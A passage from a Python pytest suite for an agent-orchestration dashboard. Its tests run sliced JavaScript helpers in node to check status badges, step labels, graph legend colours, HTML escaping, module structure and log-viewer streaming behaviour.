            if is_core_js(path):
                continue
            assert not pattern.search(path.read_text(encoding="utf-8")), f"{path.name} redeclares {name}"

    def test_time_ago_reads_a_future_timestamp_as_just_now(self) -> None:
        """Clock skew between server and browser: queue.html's former private copy showed nothing here."""
        require_node("node is required to run the dashboard helper")
        start = _CORE_JS.index("function timeAgo(")
        fn = _CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2]
        script = (
            fn + "\nconst future = new Date(Date.now() + 60000).toISOString();"
            "\nconsole.log(JSON.stringify([timeAgo(future), timeAgo(future, '-'), timeAgo(null, '-'), timeAgo('x')]));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == ["just now", "just now", "-", ""]

    def test_status_badge_returns_escaped_html_with_a_neutral_fallback(self) -> None:
        require_node("node is required to run the dashboard helper")
        names = ("escapeHtml", "sovaColor", "stateHex", "tokenClasses", "displayRow", "displayEntry")
        names += ("runStatusColors", "runStatusLabel", "_humanizeName", "statusBadge")
        tables = ("STATE_BADGE_CLASSES", "TOKEN_CLASSES", "_STATE_HEX_KEYS")
        script = (
            f"globalThis.window = globalThis; window.SOVA_DISPLAY = {json.dumps(display_payload())};\n"
            + "".join(
                _CORE_JS[_CORE_JS.index(f"var {t} = ") : _CORE_JS.index("\n};\n", _CORE_JS.index(f"var {t} = ")) + 4]
                for t in tables
            )
            + "".join(_js_function(_CORE_JS, f"function {name}(") for name in names)
            + "\nconsole.log(JSON.stringify([statusBadge('done'), statusBadge('<b>'), statusBadge('running'),"
            " statusBadge('constructor'), statusBadge('error')]));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        done, unknown, running, inherited, error = json.loads(proc.stdout)
        # The registry's colour and label, the same the agent cards and the run page show for the status
        assert done == '<span class="text-xs px-2 py-0.5 rounded bg-accent/20 text-accent">Done</span>'
        assert (
            running == '<span class="text-xs px-2 py-0.5 rounded bg-accent-green/20 text-accent-green">Running</span>'
        )
        assert error == '<span class="text-xs px-2 py-0.5 rounded bg-accent-red/20 text-accent-red">Error</span>'
        assert unknown == '<span class="text-xs px-2 py-0.5 rounded bg-gray-600/30 text-gray-400">&lt;b&gt;</span>'
        assert "bg-gray-600/30" in inherited, "an Object.prototype name must not pick up an inherited class"

    def test_spec_page_status_setter_is_not_a_second_status_badge(self) -> None:
        spec = page_source("spec")
        assert "function applySpecStatusBadge(" in spec
        assert "statusBadge(" not in spec.replace("applySpecStatusBadge(", "")

    def test_head_partial_no_longer_defines_escape_html(self) -> None:
        assert "function escapeHtml" not in (_TEMPLATES / "_head.html").read_text(encoding="utf-8")

    def test_every_page_with_the_head_partial_loads_the_core(self) -> None:
        for path in _TEMPLATES.glob("*.html"):
            source = path.read_text(encoding="utf-8")
            if '{% include "_head.html" %}' in source:
                assert _CORE_INCLUDE in source, path.name

    @pytest.mark.parametrize(
        "path", sorted(p for p in _TEMPLATES.glob("*.html") if not p.name.startswith("_")), ids=lambda p: p.name
    )
    def test_no_inline_script_uses_a_core_helper_before_the_core_runs(self, path: Path) -> None:
        """escapeHtml and friends live in the core scripts, which load last: an inline script ahead of them would
        call an undefined function (a page extending base.html is safe only inside its scripts block).
        Partials are skipped: none holds an inline script that runs on load."""
        source = path.read_text(encoding="utf-8")
        if "{% extends" in source:
            marker = source.find("{% block scripts %}")
            early = source if marker == -1 else source[:marker]
        else:
            app = source.find(_CORE_INCLUDE)
            early = source if app == -1 else source[:app]
        for script in re.findall(r"<script(?![^>]*\bsrc=)[^>]*>(.*?)</script>", early, re.DOTALL):
            assert not _CORE_HELPER_CALL.search(script), f"{path.name}: inline script calls a core helper too early"

    def test_escape_html_escapes_quotes_and_tolerates_non_strings(self) -> None:
        require_node("node is required to run the dashboard helper")
        start = _CORE_JS.index("function escapeHtml(")
        fn = _CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2]
        script = fn + '\nconsole.log(JSON.stringify([escapeHtml(`<a href="x">\'`), escapeHtml(0), escapeHtml(null)]));'
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert proc.stdout.strip() == '["&lt;a href=&quot;x&quot;&gt;&#39;","0",""]'


class TestOneStepLabelTable:
    """#1277, #1279: the status badge, the step pipeline bar and the run page read the registry's one step table."""

    def test_no_client_step_label_table_exists(self) -> None:
        pages = [p for p in [*_TEMPLATES.glob("*.html"), *(_STATIC / "js").rglob("*.js")] if not is_core_js(p)]
        sources = [_CORE_JS, *(p.read_text(encoding="utf-8") for p in pages)]
        tables = [name for src in sources for name in re.findall(r"\b(?:var|const|let)\s+(\w*STEP_LABELS\w*)\s*=", src)]
        assert tables == []
        assert "labels = {" not in core_js("pipeline.js"), "the pipeline bar keeps no per-variant label map"

    def test_short_and_running_labels_fall_back_to_the_step_name(self) -> None:
        require_node("node is required to run the step label helpers")
        table = f"globalThis.window = globalThis;\nwindow.SOVA_DISPLAY = {json.dumps(display_payload())};\n"
        helpers = "".join(
            _js_function(_CORE_JS, f"function {name}(")
            for name in ("displayRow", "displayEntry", "_humanizeName", "stepShortLabel", "stepRunningLabel")
        )
        steps = ["develop", "rearrange_commits", "address_review", "new_step", "constructor"]
        script = (
            table
            + helpers
            + f"\nconst steps = {json.dumps(steps)};"
            + "\nconsole.log(JSON.stringify(steps.map((s) => [stepShortLabel(s), stepRunningLabel(s)])));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == [
            ["Develop", "Developing"],
            ["Rearrange", "Rearrange commits"],
            ["Address", "Addressing review"],
            ["new_step", "New step"],
            ["constructor", "Constructor"],
        ]

    def test_the_run_page_names_its_steps_from_the_table(self) -> None:
        run_detail = page_source("run_detail")
        assert "stepShortLabel(s.step_name)" in run_detail
        assert "STEP_LABELS" not in run_detail


def _strip_exports(source: str) -> str:
    """An ES module slice as a plain script: the `export ` that starts a declaration line is dropped."""
    return re.sub(r"^export ", "", source, flags=re.MULTILINE)


class TestSupervisorGraphLegend:
    """The graph legend is built from the labels and tokens the API attaches to nodes, not a second palette."""

    _SOURCE = page_source("supervisor")

    def _legend_block(self) -> str:
        start = self._SOURCE.index("Dependency Graph <span")
        return self._SOURCE[start : self._SOURCE.index('id="hide-done-btn"', start)]

    def test_state_entries_are_rendered_from_node_tokens(self) -> None:
        assert 'id="graph-state-legend"' in self._legend_block()
        assert "function renderStateLegend(" in self._SOURCE
        assert "stateHex(token)" in self._SOURCE
        assert "renderStateLegend(visibleNodes);" in self._SOURCE

    def test_graph_key_includes_the_display_fields_the_renderer_reads(self) -> None:
        """pr_state is collapsed (review_addressed reads awaiting_review, approved reads approved_ci_green),
        but the dot and the drawer draw the raw state's color and label, so the key must change with them."""
        key = self._SOURCE[self._SOURCE.index("function _computeGraphKey(") :]
        key = key[: key.index("\n}\n")]
        for field in ("n.pr_state_color", "n.pr_state_label", "n.state_color"):
            assert field in key, field

    def test_graph_key_changes_when_only_the_raw_pr_state_changes(self) -> None:
        require_node("node is required to run the graph key")
        start = self._SOURCE.index("function _suitabilityKey(")
        fn = self._SOURCE[start : self._SOURCE.index("\n}\n", start) + 2]
        start = self._SOURCE.index("function _computeGraphKey(")
        fn += self._SOURCE[start : self._SOURCE.index("\n}\n", start) + 2]
        node = {"id": 1, "state": "in_review", "state_color": "green", "pr_state": "awaiting_review"}
        before = {**node, "pr_state_color": "blue", "pr_state_label": "Awaiting Review"}
        after = {**node, "pr_state_color": "lavender", "pr_state_label": "Review Addressed"}
        script = (
            fn + f"\nconst a = {json.dumps({'nodes': [before], 'edges': []})};"
            f"\nconst b = {json.dumps({'nodes': [after], 'edges': []})};"
            "\nconsole.log(JSON.stringify([_computeGraphKey(a) === _computeGraphKey(b),"
            " _computeGraphKey(a) === _computeGraphKey(a)]));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == [False, True]

    @staticmethod
    def _run_template_functions(names: list[str], expression: str) -> object:
        """Evaluate `expression` in node against the named top-level functions of the supervisor page modules."""
        require_node("node is required to run the graph functions")
        src = TestSupervisorGraphLegend._SOURCE
        parts = []
        for name in names:
            start = src.index(f"function {name}(")
            parts.append(src[start : src.index("\n}\n", start) + 2])
        # The constants are exports of graph-model.js, sliced from that file alone; node runs them as a plain script,
        # so only a declaration's leading `export ` is dropped, never one inside a string.
        model = (_STATIC / "js" / "pages" / "supervisor" / "graph-model.js").read_text(encoding="utf-8")
        const = _strip_exports(model[model.index("const GRAPH_DIM_OPACITY") : model.index("function nodeMode(")])
        badges_start = src.index("const DRAWER_BADGE_MODES")
        badges = src[badges_start : src.index(";\n", badges_start) + 2]
        # The mode labels and tokens come from the display registry, as base.html emits it.
        registry = f"globalThis.window = globalThis; window.SOVA_DISPLAY = {json.dumps(display_payload())};\n"
        helpers = [
            registry,
            "const esc = s => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');\n",
        ]
        # The queue button names its handler through the shared dispatcher, so its real actionAttrs() is evaluated.
        dispatcher = _DISPATCHER_JS.read_text(encoding="utf-8")
        attrs_start = dispatcher.index("export function actionAttrs(")
        helpers.append(_strip_exports(dispatcher[attrs_start : dispatcher.index("\n}\n", attrs_start) + 3]))
        # The drawer badges go through the core badge component, so the real one is evaluated with them.
        badge_start = _CORE_JS.index("var STATE_BADGE_CLASSES = {")
        badge_src = _CORE_JS[badge_start : _CORE_JS.index("\n};\n", badge_start) + 4]
        for fn in (
            "stateBadgeClasses",
            "escapeHtml",
            "_attrsHtml",
            "_extraClass",
            "badgeHtml",
            "displayRow",
            "displayEntry",
        ):
            fn_start = _CORE_JS.index(f"function {fn}(")
            badge_src += _CORE_JS[fn_start : _CORE_JS.index("\n}\n", fn_start) + 2] + "\n"
        script = (
            "".join(helpers)
            + badge_src
            + const
            + badges
            + "\n".join(parts)
            + f"\nconsole.log(JSON.stringify({expression}));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_graph_key_changes_when_only_the_reasons_change(self) -> None:
        """A hold added to an already dependency-blocked node keeps the mode `blocked` and changes the reasons."""
        blocked = {"mode": "blocked", "eligible": False, "reasons": [{"source": "dependency", "value": 1}]}
        held = self._held_node()["suitability"]
        a = {"nodes": [{"id": 2, "state": "triaged", "suitability": blocked}], "edges": []}
        b = {"nodes": [{"id": 2, "state": "triaged", "suitability": held}], "edges": []}
        assert self._run_template_functions(
            ["_suitabilityKey", "_computeGraphKey"],
            f"[_computeGraphKey({json.dumps(a)}) === _computeGraphKey({json.dumps(b)})]",
        ) == [False]

    def test_graph_key_changes_when_only_the_lane_changes(self) -> None:
        """A blocked issue that gains `agent:ready` keeps its mode, its reasons and both label flags."""
        blocker = Task(id="1", title="Blocker", state=TaskState.BACKLOG)
        graphs = []
        for labels in ([], ["agent:ready"]):
            waiting = Task(id="2", title="W", state=TaskState.TRIAGED, labels=labels, body="## Dependencies\n- #1\n")
            graphs.append(json.dumps(DependencyGraph([blocker, waiting]).to_dict()))
        assert self._run_template_functions(
            ["_suitabilityKey", "_computeGraphKey"],
            f"[_computeGraphKey({graphs[0]}) === _computeGraphKey({graphs[1]})]",
        ) == [False]

    def test_node_without_a_verdict_falls_back_to_the_legacy_flags(self) -> None:
        nodes = [{"is_human_only": True}, {"is_interactive_recommended": True}, {}]
        modes = self._run_template_functions(["nodeMode"], f"{json.dumps(nodes)}.map(nodeMode)")
        assert modes == ["human", "interactive", None]
        assert self._run_template_functions(["nodeMode"], 'nodeMode({suitability: {mode: "blocked"}})') == "blocked"

    def test_one_dim_level_sits_strictly_between_done_and_full_opacity(self) -> None:
        values = re.findall(r"GRAPH_DIM_OPACITY\s*=\s*([0-9.]+)", self._SOURCE)
        assert len(values) == 1
        assert 0.35 < float(values[0]) < 1.0
        assert "const GRAPH_DIMMED_MODES = new Set(['human', 'epic', 'blocked', 'unclassified']);" in self._SOURCE

    def test_next_up_renders_the_work_board_up_next_as_returned(self) -> None:
        """The Work page's Up next drops hidden and queued issues, so the raw ranking would not match it."""
        loader = self._SOURCE[self._SOURCE.index("async function loadNextUp(") :]
        loader = loader[: loader.index("\n}\n")]
        assert "/work/board" in loader
        assert ".up_next" in loader
        assert not re.search(r"\.(sort|filter|slice)\(", loader)

    _DRAWER_FUNCTIONS = ["isDoneState", "nodeMode", "nodeReasonLabel", "drawerModeBadges", "drawerQueueHtml"]

    @staticmethod
    def _held_node() -> dict:
        """The production classifier's node for an `agent:on-hold` ticket, as the graph API serializes it."""
        task = Task(id="7", title="Held", state=TaskState.TRIAGED, labels=["agent:on-hold"])
        return json.loads(json.dumps(DependencyGraph([task]).to_dict()["nodes"][0]))

    def test_held_ticket_drawer_shows_blocked_badge_and_hold_chip_and_no_queue_button(self) -> None:
        held = self._held_node()
        assert held["suitability"]["mode"] == "blocked"
        badges, queue = self._run_template_functions(
            self._DRAWER_FUNCTIONS, f"[drawerModeBadges({json.dumps(held)}), drawerQueueHtml({json.dumps(held)})]"
        )
        assert ">Blocked</span>" in badges
        assert re.search(r'class="sova-badge [^"]*dep-reason-chip">agent:on-hold</span>', badges)
        assert queue == ""

    def test_held_ticket_waiting_on_a_dependency_shows_both_reason_chips(self) -> None:
        blocker = Task(id="1", title="Blocker", state=TaskState.BACKLOG)
        held = Task(
            id="2", title="Held", state=TaskState.TRIAGED, labels=["agent:on-hold"], body="## Dependencies\n- #1\n"
        )
        node = {n["id"]: n for n in DependencyGraph([blocker, held]).to_dict()["nodes"]}[2]
        badges = self._run_template_functions(self._DRAWER_FUNCTIONS, f"drawerModeBadges({json.dumps(node)})")
        assert re.search(r'class="sova-badge [^"]*dep-reason-chip">agent:on-hold</span>', badges)
        assert re.search(r'class="sova-badge [^"]*dep-reason-chip">Waiting on #1</span>', badges)

    @pytest.mark.parametrize(
        ("labels", "shown"),
        [
            pytest.param(["agent:ready"], "Lane: SOVA work", id="autonomous"),
            pytest.param(["agent:interactive-recommended"], "Lane: Interactive", id="interactive"),
            pytest.param(["agent:human-only"], "Lane: Human only", id="human"),
            pytest.param(["agent:on-hold", "agent:ready"], None, id="on-hold"),
        ],
    )
    def test_the_drawer_shows_a_blocked_nodes_lane_and_nothing_without_one(
        self, labels: list[str], shown: str | None
    ) -> None:
        blocker = Task(id="1", title="Blocker", state=TaskState.BACKLOG)
        waiting = Task(id="2", title="W", state=TaskState.TRIAGED, labels=labels, body="## Dependencies\n- #1\n")
        node = {n["id"]: n for n in DependencyGraph([blocker, waiting]).to_dict()["nodes"]}[2]

        badges = self._run_template_functions(
            [*self._DRAWER_FUNCTIONS, "drawerLaneBadge", "showDrawer"],
            """(() => {
              let badges = '';
              const element = () => ({ style: {}, classList: { add() {}, remove() {} }, scrollIntoView() {},
                insertAdjacentHTML(_where, html) { badges = html; } });
              Object.assign(globalThis, { stateHex: () => '', githubRepo: '', pageUrl: path => path,
                document: { getElementById: id => (id === 'drawer-status-badges' ? null : element()) } });
              showDrawer(%s);
              return badges;
            })()"""
            % json.dumps(node),
        )

        assert re.findall(r">(Lane: [^<]*)</span>", badges) == ([shown] if shown else [])

    def test_next_up_live_region_is_the_stale_status_only(self) -> None:
        """loadNextUp() rebuilds the chips on every refresh, so the container must not announce them."""
        container = re.search(r'<div id="graph-next-up"[^>]*>', self._SOURCE)
        assert container
        assert "aria-live" not in container.group(0)
        assert re.search(r'<span id="next-up-stale"[^>]*aria-live="polite"', self._SOURCE)

    def test_drawer_queue_button_follows_eligibility_and_keeps_the_in_queue_label(self) -> None:
        eligible = {"id": 3, "state": "triaged", "suitability": {"mode": "autonomous", "eligible": True, "reasons": []}}
        queued = {**eligible, "suitability": {**eligible["suitability"], "eligible": False}, "queue_position": 2}
        done = {**eligible, "state": "done"}
        add, in_queue, finished = self._run_template_functions(
            self._DRAWER_FUNCTIONS, f"{json.dumps([eligible, queued, done])}.map(drawerQueueHtml)"
        )
        assert "dep-queue-btn" in add
        # The button reaches the dispatcher: its action name and the JSON arguments the click hands the handler.
        assert re.search(r'\sdata-action="drawer-add-to-queue"', add)
        args = re.search(r'\sdata-args="([^"]*)"', add)
        assert args
        assert json.loads(html.unescape(args.group(1))) == [3]
        assert "In queue (Q2)" in in_queue
        assert finished == ""

    def test_drawer_reason_chips_are_escaped(self) -> None:
        node = {"suitability": {"mode": "human", "reasons": [{"source": "label", "value": "<b>x</b>"}]}}
        badges = self._run_template_functions(self._DRAWER_FUNCTIONS, f"drawerModeBadges({json.dumps(node)})")
        assert "&lt;b&gt;x&lt;/b&gt;" in badges
        assert "<b>" not in badges

    def test_legend_names_every_dimmed_mode(self) -> None:
        """Unclassified is agent-eligible yet dimmed, so the legend lists the modes, not "no agent will run it"."""
        dimmed = re.search(r"Dimmed = ([^<]+)<", self._legend_block())
        assert dimmed
        for mode in ("human", "epic", "blocked", "unclassified"):
            assert mode in dimmed.group(1)

    def test_legend_does_not_hard_code_a_state_meaning(self) -> None:
        """A static "Awaiting" yellow dot is what made an ordinary triaged node read as waiting for approval."""
        assert "Awaiting" not in self._legend_block()

    def test_legend_has_no_hex_color_literal(self) -> None:
        legend = self._legend_block()
        assert not re.search(r"#[0-9a-fA-F]{6}", legend)
        assert 'style="background:#' not in legend

    def test_node_renderer_reads_state_colors_from_the_shared_palette(self) -> None:
        """Human, Interactive, Queued and the run-status dots are drawn in colors the legend also shows, so they
        come from stateHex()/SOVA_COLORS like the legend's. The milestone lane palette is not a state color and
        keeps its literals; a state hex anywhere else fails here."""
        state_hexes = ("#f38ba8", "#fab387", "#a6e3a1", "#74c7ec")
        not_state = re.compile(r"^\s*\{ bg: '#")
        offenders = [
            line.strip()
            for line in self._SOURCE.splitlines()
            if any(h in line.lower() for h in state_hexes) and not not_state.match(line)
        ]
        assert offenders == []

    def test_every_hex_in_the_page_is_a_palette_tint(self) -> None:
        """Priority colors, edge strokes and arrow markers read SOVA_COLORS; only the milestone PALETTE bg/border
        tints are literals."""
        allowed = re.compile(r"^\s*\{ bg: '#")
        offenders = [
            line.strip()
            for line in self._SOURCE.splitlines()
            if re.search(r"(?<![\w&])#(?:[0-9a-fA-F]{8}|[0-9a-fA-F]{6}|[0-9a-fA-F]{3})\b", line)
            and not allowed.match(line)
        ]
        assert offenders == []

    def test_priority_colors_edge_strokes_and_markers_read_the_shared_palette(self) -> None:
        assert "return token ? stateHex(token) : null;" in self._SOURCE
        edges = re.search(r"const EDGE_COLORS = \{[^}]*\};", self._SOURCE)
        assert edges
        assert edges.group().count("sovaColor(") == 4
        assert "addMarker('arr-" in self._SOURCE
        assert "marker').attr('id', id)" not in self._SOURCE or "fill', color" in self._SOURCE

    def test_pulse_keyframes_use_theme_variables(self) -> None:
        keyframes = self._SOURCE[self._SOURCE.index("@keyframes graph-node-pulse") :]
        keyframes = keyframes[: keyframes.index("}\n.graph-node-highlight")]
        assert not re.search(r"#[0-9a-fA-F]{6}", keyframes)


class TestAgentsModuleResponsibilities:
    """Each page module owns one group of behavior, and nothing depends on another module having initialised."""

    def test_log_viewer_holds_only_the_viewer(self) -> None:
        viewer = _module_source("log-viewer")
        for name in ("renderAgentCard", "renderCompletedCard", "executeHandoffAction", "triggerRebase", "stopAgent"):
            assert name not in viewer, name
        for name in ("loadHistory", "renderHistoryTable", "rerunAgent", "enhancePlannerCards"):
            assert name not in viewer, name
        assert "function viewLogs(" in viewer
        for shared in ("EventSource", "fetchAPI(", "setTimeout(", "function formatLogLine("):
            assert shared not in viewer, f"{shared} belongs to the shared output helper in core/output.js"
        assert "sovaOutputStream(" in viewer
        assert "sovaOutputRenderer(" in viewer

    @pytest.mark.parametrize(
        ("module", "names"),
        [
            ("agent-cards", ["loadAgents", "renderCompletedCard", "enhancePlannerCards", "createPlannerIssues"]),
            ("launch-modal", ["rerunAgent", "showLaunchModal"]),
            ("history", ["loadHistory", "renderHistoryTable", "switchTab", "refreshHistoryAfterRun"]),
        ],
    )
    def test_agent_cards_and_history_own_their_functions(self, module: str, names: list[str]) -> None:
        source = _module_source(module)
        for name in names:
            assert re.search(rf"function {name}\(", source), f"{name} is not in {module}.js"

    def test_broken_avatar_handler_is_registered_once_by_the_shared_dispatcher_module(self) -> None:
        """PR rows emit data-hide-on-error, and the shared dispatcher owns the listener, not a page module."""
        owners = [name for name, src in _all_page_sources().items() if "img[data-hide-on-error]" in src]
        assert owners == ["actions"]
        assert "document.addEventListener('error'" in _module_source("actions")

    def test_history_tab_return_refreshes_the_visible_list(self) -> None:
        """One visibility-aware poll refreshes whichever tab is shown, since both tabs share one table; a
        separate visibilitychange handler would refresh it twice."""
        source = _module_source("history")
        assert "visibilityAwarePoll(_refreshHistory, _POLL_MS);" in source
        assert "document.addEventListener('visibilitychange'" not in source
        switch = source[source.index("function switchTab(") :]
        assert "_state.tab = " in switch[: switch.index("\n}\n")]

    @pytest.mark.parametrize(
        ("status", "finished"),
        [
            ("done", True),
            ("failed", True),
            ("rejected", True),
            ("interrupted", True),
            ("stopped", True),
            ("paused", False),
            ("awaiting_approval", False),
            ("running", False),
            ("pending", False),
        ],
    )
    def test_finished_runs_come_from_the_shared_terminal_set(self, status: str, finished: bool) -> None:
        """A paused run or one awaiting approval can still write, so it streams; the rest are read from line 0."""
        require_node("node is required to run the finished-run helper")
        assert "_TERMINAL" not in _module_source("log-viewer").replace("_STATUS_TERMINAL", "")
        terminal = re.search(r"^var _STATUS_TERMINAL = .*;$", _CORE_JS, re.MULTILINE)
        assert terminal
        fn = _js_function(_CORE_JS, "function sovaOutputFinished(status)")
        proc = subprocess.run(
            ["node", "-e", f"{terminal.group(0)}\n{fn}\nconsole.log(sovaOutputFinished({json.dumps(status)}));"],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr
        assert proc.stdout.strip() == str(finished).lower()

    def test_rerun_needs_an_issue_to_relaunch(self) -> None:
        cards = _module_source("agent-cards")
        completed = cards[cards.index("function renderCompletedCard(") :]
        completed = completed[: completed.index("\n}\n")]
        assert "var rerunBtn = agent.issue" in completed
        launch = _module_source("launch-modal")
        handler = launch[launch.index("'rerun': function(el, e) {") :]
        assert "if (!issue) return;" in handler[: handler.index("\n    },")]

    def test_rerun_is_registered_by_the_launch_modal_not_by_a_module_that_renders_the_button(self) -> None:
        """History, the interrupted-runs banner and the planner cards all emit it; it opens the launch
        modal, so it is registered beside the other launch actions and no card module's init gates it."""
        owners = [name for name, src in _all_page_sources().items() if "'rerun': function" in src]
        assert owners == ["launch-modal"]
        emitters = {
            name
            for name, src in _all_page_sources().items()
            if "actionAttrs('rerun'" in src or 'data-action="rerun"' in src
        }
        assert {"history", "live-status", "agent-cards"} <= emitters
        assert "launch-modal.js" not in _module_source("agent-cards")

    def test_pr_tracker_mine_filter_reads_the_user_from_the_page(self) -> None:
        """The template writes the configured user on the panel; with none, Mine says so instead of "No open PRs"."""
        tracker = _module_source("pr-tracker")
        assert "panel.getAttribute('data-github-user')" in tracker
        render = tracker[tracker.index("function _renderPrTracker()") :]
        render = render[: render.index("\n}\n")]
        assert render.index("!_githubUser()") < render.index("No open PRs")
        assert "No GitHub user is configured" in render
        assert "data-github-user=\"{{ github_user() or '' }}\"" in _WORK_TEMPLATE.read_text(encoding="utf-8")

    def test_interrupted_check_runs_on_load_tab_return_and_socket_open(self) -> None:
        live = _module_source("live-status")
        assert "onOpen: checkInterrupted" in live, "a reconnect can follow a gap long enough to interrupt a run"
        assert "visibilityAwarePoll(checkInterrupted, 30000);" in live
        assert "immediate" not in live

    def test_poll_helper_runs_at_once_and_on_every_tab_return(self) -> None:
        require_node("node is required to run the poll helper")
        start = _CORE_JS.index("function visibilityAwarePoll(")
        fn = _CORE_JS[start : _CORE_JS.index("\n}\n", start) + 2]
        script = f"""
let listener; let calls = 0;
globalThis.document = {{ hidden: false, addEventListener: (t, f) => {{ listener = f; }} }};
globalThis.setInterval = () => 1; globalThis.clearInterval = () => {{}};
{fn}
visibilityAwarePoll(() => {{ calls++; }}, 1000);
const atStart = calls;
document.hidden = true; listener();
const whileHidden = calls;
document.hidden = false; listener();
console.log(JSON.stringify([atStart, whileHidden, calls]));
"""
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == [1, 1, 2]

    def test_modules_read_storage_only_through_the_safe_helpers(self) -> None:
        """Both read it while the module evaluates, where a throwing localStorage blanks the whole page."""
        for name in ("pr-tracker", "work/board"):
            assert not re.search(r"\blocalStorage\.", _module_source(name)), name

    def test_dead_code_the_split_carried_over_is_gone(self) -> None:
        assert "agent-role" not in _module_source("launch-modal")


class TestVisualAuditSkillChecksTheClientPatterns:
    """Both hand-authored copies (Claude Code and Codex) carry the same three mechanical greps."""

    @pytest.mark.parametrize("rel", [".claude/skills/visual-audit/SKILL.md", ".agents/skills/visual-audit/SKILL.md"])
    def test_skill_greps_for_small_text_raw_fetch_and_raw_set_interval(self, rel: str) -> None:
        skill = (DASHBOARD_DIR.parents[1] / rel).read_text(encoding="utf-8")
        assert r"text-\[(9|10|11)px\]" in skill
        assert "--include='*.js'" in skill, "the font-size check must cover JS-rendered markup"
        assert r"-E '\bfetch\('" in skill
        assert "fetchAPI" in skill
        assert "'setInterval('" in skill
        assert "visibilityAwarePoll" in skill


class TestLogViewerResumeAfterHiddenTab:
    def test_a_line_written_during_the_backfill_is_shown_once_and_in_order(self, tmp_path: Path) -> None:
        require_node("node is required to run the log viewer")
        script = tmp_path / "resume.mjs"
        script.write_text(_LOG_HARNESS_PRELUDE + _LOG_RESUME_SCENARIO, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(_STATIC)], capture_output=True, text=True, timeout=60, check=False
        )
        assert proc.returncode == 0, proc.stderr
        result = json.loads(proc.stdout)
        assert result["before"] == ["live-1"]
        assert result["closedOnHide"] is True
        assert result["reconnected"] is True
        assert result["backfillBeforeConnected"] == 0, "the backfill must wait for the stream to be subscribed"
        assert result["backfillAfterConnected"] == 1
        assert result["heldWhileInFlight"] == ["live-1"], "lines pushed during the backfill are held, not rendered"
        assert result["afterBackfill"] == ["l1", "l2", "l3", "l4"], "l3 is in the snapshot and the stream: once"
        assert result["afterLive"] == ["l1", "l2", "l3", "l4", "l5"]

    def test_a_poll_in_flight_when_the_tab_is_hidden_does_not_double_the_chain(self, tmp_path: Path) -> None:
        require_node("node is required to run the log viewer")
        script = tmp_path / "poll.mjs"
        script.write_text(_LOG_HARNESS_PRELUDE + _LOG_POLL_SCENARIO, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(_STATIC)], capture_output=True, text=True, timeout=60, check=False
        )
        assert proc.returncode == 0, proc.stderr
        result = json.loads(proc.stdout)
        assert result["firstPollInFlight"] == 1
        assert result["secondPollInFlight"] == 2, "returning to the tab restarts polling"
        assert result["afterStalePoll"] == [], "the pre-hide response must be dropped"
        assert result["afterCurrentPoll"] == ["a"], "the line is appended once, not once per chain"

    def test_opening_a_run_that_is_in_the_active_list_opens_one_stream_and_one_backfill(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_OPEN_ACTIVE_RUN_SCENARIO)
        assert result["sourcesBeforeOpen"] == 0, "the tab strip alone never opens a stream for a log nobody opened"
        assert result["sources"] == 1, "ensure() from the tab repaint must not open a stream that start() replaces"
        assert result["closedSources"] == 0
        assert result["sourceUrls"] == ["/api/agents/7/output/stream"]
        assert result["outputFetches"] == 0, "the backfill waits for the stream's connected event, and runs once"

    def test_the_tab_strip_telling_the_stream_its_run_finished_ends_the_poll_chain(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_STATUS_CHANGE_SCENARIO)
        assert result["rescheduledWhileRunning"] == 1, "a run still running keeps being polled"
        assert result["lastReads"] == 1
        assert result["rescheduledAfterDone"] == 0, "the read after the status turned done is the last one"
        assert result["newSources"] == 1, "no new stream is opened for the status change"

    def test_an_empty_active_list_clears_the_tab_strip_but_keeps_the_open_log(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_EMPTY_TABS_SCENARIO)
        assert result["openRun"] == 7, "a finished run's log opened from the board must stay open"
        assert result["tabs"] == ""

    def test_a_cut_active_list_says_more_agents_are_running(self, tmp_path: Path) -> None:
        """``GET /agents/active`` caps the CLI-started runs it lists: a cut list must not pass for all of them."""
        result = self._run(tmp_path, _LOG_TRUNCATED_TABS_SCENARIO)
        assert "More running agents not shown" in result["cut"]
        assert "More running agents not shown" not in result["whole"]
        assert "#1" in result["whole"]

    def _run(self, tmp_path: Path, scenario: str) -> dict:
        require_node("node is required to run the log viewer")
        script = tmp_path / "scenario.mjs"
        script.write_text(_LOG_HARNESS_PRELUDE + scenario, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(_STATIC)], capture_output=True, text=True, timeout=60, check=False
        )
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_identical_repeated_lines_are_not_collapsed_when_the_stream_reports_its_sequence(
        self, tmp_path: Path
    ) -> None:
        """Text matching would drop all three "dot" lines the stream held; the sequence numbers say only two repeat."""
        result = self._run(tmp_path, _LOG_EXACT_OVERLAP_SCENARIO)
        assert result["afterBackfill"] == ["p", "dot", "dot", "dot", "dot"]

    def test_a_run_that_ends_during_the_backfill_still_renders_it(self, tmp_path: Path) -> None:
        result = self._run(tmp_path, _LOG_DONE_DURING_BACKFILL_SCENARIO)
